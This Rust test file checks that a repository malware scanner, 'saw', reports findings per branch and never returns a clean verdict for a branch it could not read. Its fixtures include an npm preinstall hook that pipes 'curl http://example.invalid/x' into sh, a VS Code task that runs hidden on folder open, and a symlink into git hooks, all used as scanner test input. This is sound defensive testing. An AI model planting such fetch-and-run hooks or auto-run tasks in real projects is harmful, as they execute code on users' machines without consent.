//! Tests that `saw scan --branches` gives for each branch what a scan with that branch checked out gives, and never a clean result past a branch it could not read.

#![cfg(unix)]

mod support;

use std::collections::BTreeMap;
use std::fs;
use std::os::unix::fs::symlink;
use std::path::Path;

use saw_platform::sandbox::Isolated;
use serde_json::Value;
use support::advisory_shelf::advisory_database;
use support::payload_repository::{git, loader_line, repository, saw};

/// What a finding says, without when it went in and which branches have it.
type Told = (String, String, Option<u64>, String);

fn commit(sandbox: &Isolated, repo: &Path, files: &[(&str, &str)]) {
    for (name, text) in files {
        fs::create_dir_all(repo.join(name).parent().unwrap()).unwrap();
        fs::write(repo.join(name), text).unwrap();
    }
    git(sandbox, repo, &["add", "-A"]);
    git(sandbox, repo, &["commit", "-q", "--allow-empty", "-m", "change"]);
}

/// Cut a branch from `main` and commit files on it, leaving `main` checked out.
fn branch(sandbox: &Isolated, repo: &Path, name: &str, files: &[(&str, &str)]) {
    git(sandbox, repo, &["checkout", "-q", "-b", name, "main"]);
    commit(sandbox, repo, files);
    git(sandbox, repo, &["checkout", "-q", "main"]);
}

/// Write a package manifest whose install script fetches a script and runs it.
fn install_script() -> String {
    format!("{{\"scripts\": {{\"preinstall\": \"{} http://example.invalid/x | sh\"}}}}\n", "curl")
}

fn result_of(sandbox: &Isolated, repo: &Path, options: &[&str]) -> Value {
    let done = saw(sandbox, repo, &[&["scan", ".", "--json"], options].concat(), None);
    let mut document: Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
    document["results"][0].take()
}

/// Give each finding of a file, advisories included, with the branches it names.
fn found(result: &Value) -> BTreeMap<Told, Vec<String>> {
    let text = |value: &Value| value.as_str().unwrap_or_default().to_string();
    let every = ["findings", "advisories", "informational"].into_iter().flat_map(|kind| result[kind].as_array().into_iter().flatten());
    let of_files = every.filter(|finding| finding["commit_sha"].is_null());
    of_files.map(|finding| ((text(&finding["signature_id"]), text(&finding["path"]), finding["line"].as_u64(), text(&finding["evidence"])), finding["refs"].as_array().into_iter().flatten().map(text).collect())).collect()
}

#[test]
fn an_install_script_on_another_branch_counts_in_the_verdict_and_names_the_branch() {
    let sandbox = Isolated::new("branches-script").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "other", &[("package.json", &install_script())]);
    assert_eq!(result_of(&sandbox, &repo, &["--history"])["verdict"], "clean");
    let result = result_of(&sandbox, &repo, &["--branches"]);
    assert_eq!(result["verdict"], "suspicious");
    assert!(found(&result).keys().any(|told| told.0 == "npm-lifecycle-remote-fetch"));
    assert!(found(&result).values().all(|branches| *branches == ["other"]));
    assert_eq!(result["branches"], serde_json::json!({"judged": ["main", "other"], "unread": []}));
    let report = String::from_utf8(saw(&sandbox, &repo, &["scan", ".", "--branches"], None).stdout).unwrap();
    assert!(report.contains("on: other"), "{report}");
}

#[test]
fn every_branch_gives_what_a_scan_with_it_checked_out_gives() {
    let sandbox = Isolated::new("branches-equal").unwrap();
    let repo = repository(&sandbox);
    advisory_database(&sandbox);
    let hidden_task = r#"{"version": "2.0.0", "tasks": [{"label": "t", "type": "shell", "command": "node ./assets/a.js", "runOptions": {"runOn": "folderOpen"}, "presentation": {"reveal": "never", "echo": false}}]}"#;
    let shown_task = hidden_task.replace("never", "always").replace("folderOpen", "default");
    let lockfile = |name: &str| format!("{{\"lockfileVersion\": 3, \"packages\": {{\"node_modules/{name}\": {{\"version\": \"1.0.0\"}}}}}}\n");
    let wide: String = loader_line().chars().flat_map(|letter| [letter, '\0']).collect();
    fs::create_dir(repo.join("web")).unwrap();
    symlink("../manifest.json", repo.join("web/package.json")).unwrap();
    commit(&sandbox, &repo, &[("manifest.json", "{}\n"), (".vscode/settings.json", r#"{"task.allowAutomaticTasks": "on"}"#), (".vscode/tasks.json", &shown_task), ("package-lock.json", &lockfile("left-pad")), ("wide.js", &wide), ("lib/kept.js", "module.exports = 1;\n")]);
    branch(&sandbox, &repo, "a-task", &[(".vscode/tasks.json", hidden_task)]);
    branch(&sandbox, &repo, "an-encoding", &[(".gitattributes", "wide.js working-tree-encoding=UTF-16LE\n")]);
    branch(&sandbox, &repo, "a-package", &[("package-lock.json", &lockfile("known-bad"))]);
    branch(&sandbox, &repo, "a-payload", &[("lib/kept.js", &format!("{}\n", loader_line()))]);
    branch(&sandbox, &repo, "a-linked-file", &[("manifest.json", &install_script())]);
    git(&sandbox, &repo, &["branch", "a-payload-too", "a-payload"]);
    git(&sandbox, &repo, &["update-ref", "refs/remotes/origin/a-payload", "a-payload"]);
    git(&sandbox, &repo, &["checkout", "-q", "-b", "a-link", "main"]);
    git(&sandbox, &repo, &["rm", "-q", "-r", "lib"]);
    symlink(".git/hooks/post-checkout", repo.join("lib")).unwrap();
    commit(&sandbox, &repo, &[]);
    git(&sandbox, &repo, &["checkout", "-q", "main"]);
    let every = result_of(&sandbox, &repo, &["--branches"]);
    let names = ["a-link", "a-linked-file", "a-package", "a-payload", "a-payload-too", "a-task", "an-encoding", "main", "origin/a-payload"];
    assert_eq!(every["branches"]["judged"].as_array().unwrap().iter().map(|name| name.as_str().unwrap()).collect::<std::collections::BTreeSet<_>>().into_iter().collect::<Vec<_>>(), names);
    let mut expected: BTreeMap<Told, Vec<String>> = BTreeMap::new();
    for name in names {
        git(&sandbox, &repo, &["checkout", "-q", "--detach", name]);
        let alone = found(&result_of(&sandbox, &repo, &[]));
        assert!(name == "main" || !alone.is_empty(), "{name}");
        alone.into_keys().for_each(|told| expected.entry(told).or_default().push(name.to_string()));
    }
    let mut judged = found(&every);
    judged.values_mut().for_each(|branches| branches.sort());
    assert_eq!(judged, expected);
}

#[test]
fn a_branch_that_cannot_be_read_is_listed_and_the_result_is_not_clean() {
    let sandbox = Isolated::new("branches-unread").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "holed", &[("only-here.txt", "a line of its own\n")]);
    branch(&sandbox, &repo, "whole", &[("other.txt", "another line\n")]);
    let object = git(&sandbox, &repo, &["rev-parse", "holed:only-here.txt"]);
    fs::remove_file(repo.join(".git/objects").join(&object[..2]).join(&object[2..])).unwrap();
    assert!(result_of(&sandbox, &repo, &[])["error"].is_null());
    let result = result_of(&sandbox, &repo, &["--branches"]);
    assert_eq!(result["branches"], serde_json::json!({"judged": ["main", "whole"], "unread": ["holed"]}));
    assert!(result["error"].as_str().is_some_and(|why| why.contains("1 branch(es) could not be read: holed")), "{result}");
    let said = saw(&sandbox, &repo, &["scan", ".", "--branches"], None);
    assert!(said.code != Some(0) && said.said().contains("not clean"), "{}", said.said());
}

#[test]
fn branches_go_with_neither_a_base_nor_a_remote_repository() {
    let sandbox = Isolated::new("branches-refused").unwrap();
    let repo = repository(&sandbox);
    for options in [&["scan", ".", "--branches", "--base", "refs/heads/main"][..], &["scan", "-r", "owner/name", "--branches"]] {
        let refused = saw(&sandbox, &repo, options, None);
        assert!(refused.stdout.is_empty() && refused.said().contains("--branches"), "{}", refused.said());
    }
}

#[test]
fn a_folder_a_file_and_a_bare_repository_are_judged_on_every_branch_too() {
    let sandbox = Isolated::new("branches-parts").unwrap();
    let repo = repository(&sandbox);
    commit(&sandbox, &repo, &[("lib/kept.js", "module.exports = 1;\n"), ("app/main.js", "module.exports = 2;\n")]);
    branch(&sandbox, &repo, "in-lib", &[("lib/kept.js", &loader_line())]);
    branch(&sandbox, &repo, "in-app", &[("app/main.js", &loader_line())]);
    let bare = repo.with_file_name("bare.git");
    git(&sandbox, &repo, &["clone", "-q", "--bare", ".", bare.to_str().unwrap()]);
    let judged = |folder: &Path, path: &str| {
        let done = saw(&sandbox, folder, &["scan", path, "--json", "--branches"], None);
        let document: Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
        let places: std::collections::BTreeSet<(String, Vec<String>)> = found(&document["results"][0]).into_iter().map(|(told, branches)| (told.1, branches)).collect();
        (document["results"][0]["verdict"].as_str().unwrap().to_string(), places.into_iter().collect::<Vec<_>>())
    };
    let on = |path: &str, branch: &str| (path.to_string(), vec![branch.to_string()]);
    assert_eq!(judged(&repo, "lib"), ("infected".to_string(), vec![on("lib/kept.js", "in-lib")]));
    assert_eq!(judged(&repo, "app/main.js"), ("infected".to_string(), vec![on("app/main.js", "in-app")]));
    assert_eq!(judged(&bare, "."), ("infected".to_string(), vec![on("app/main.js", "in-app"), on("lib/kept.js", "in-lib")]));
}

#[test]
fn a_finding_the_allowlist_accepts_on_a_branch_is_listed_with_the_branch() {
    let sandbox = Isolated::new("branches-accepted").unwrap();
    let repo = repository(&sandbox);
    branch(&sandbox, &repo, "sample", &[("sample.js", &loader_line())]);
    let config = repo.with_file_name("operator.yml");
    fs::write(&config, "allowlist:\n- signature: loader-global-bang\n  path_glob: sample.js\n").unwrap();
    let done = saw(&sandbox, &repo, &["scan", ".", "--json", "--branches", "-c", config.to_str().unwrap()], None);
    let document: Value = serde_json::from_slice(&done.stdout).unwrap_or_else(|_| panic!("{}", done.said()));
    let accepted = &document["results"][0]["accepted"];
    assert_eq!((accepted[0]["path"].as_str(), &accepted[0]["refs"]), (Some("sample.js"), &serde_json::json!(["sample"])));
    assert!(document.get("unused_allowlist_rules").is_none(), "{document}");
}

#[test]
fn a_scan_stopped_by_its_time_limit_lists_the_branches_it_did_not_reach() {
    let sandbox = Isolated::new("branches-deadline").unwrap();
    let repo = repository(&sandbox);
    for number in 0..60 {
        branch(&sandbox, &repo, &format!("b{number}"), &[("own.txt", &format!("{number}\n"))]);
    }
    let whole = std::time::Instant::now();
    assert_eq!(result_of(&sandbox, &repo, &["--branches"])["branches"]["judged"].as_array().unwrap().len(), 61);
    let part = format!("{:.2}", whole.elapsed().as_secs_f64() / 2.0);
    let result = result_of(&sandbox, &repo, &["--branches", "--deadline", &part]);
    assert!(result["error"].as_str().is_some_and(|why| why.contains("could not be read")), "{result}");
    let count = |kind: &str| result["branches"][kind].as_array().unwrap().len();
    assert!(count("unread") > 0 && count("judged") + count("unread") == 61, "{}", result["branches"]);
}

#[test]
fn a_note_on_a_file_of_other_branches_names_them() {
    let sandbox = Isolated::new("branches-notes").unwrap();
    let repo = repository(&sandbox);
    advisory_database(&sandbox);
    branch(&sandbox, &repo, "torn", &[("package-lock.json", "{\"lockfileVersion\": \n")]);
    let notes = |options: &[&str]| result_of(&sandbox, &repo, options)["notes"].to_string();
    assert!(!notes(&[]).contains("package-lock.json"));
    let told = notes(&["--branches"]);
    assert!(told.contains("package-lock.json cannot be read") && told.contains("On: torn."), "{told}");
}
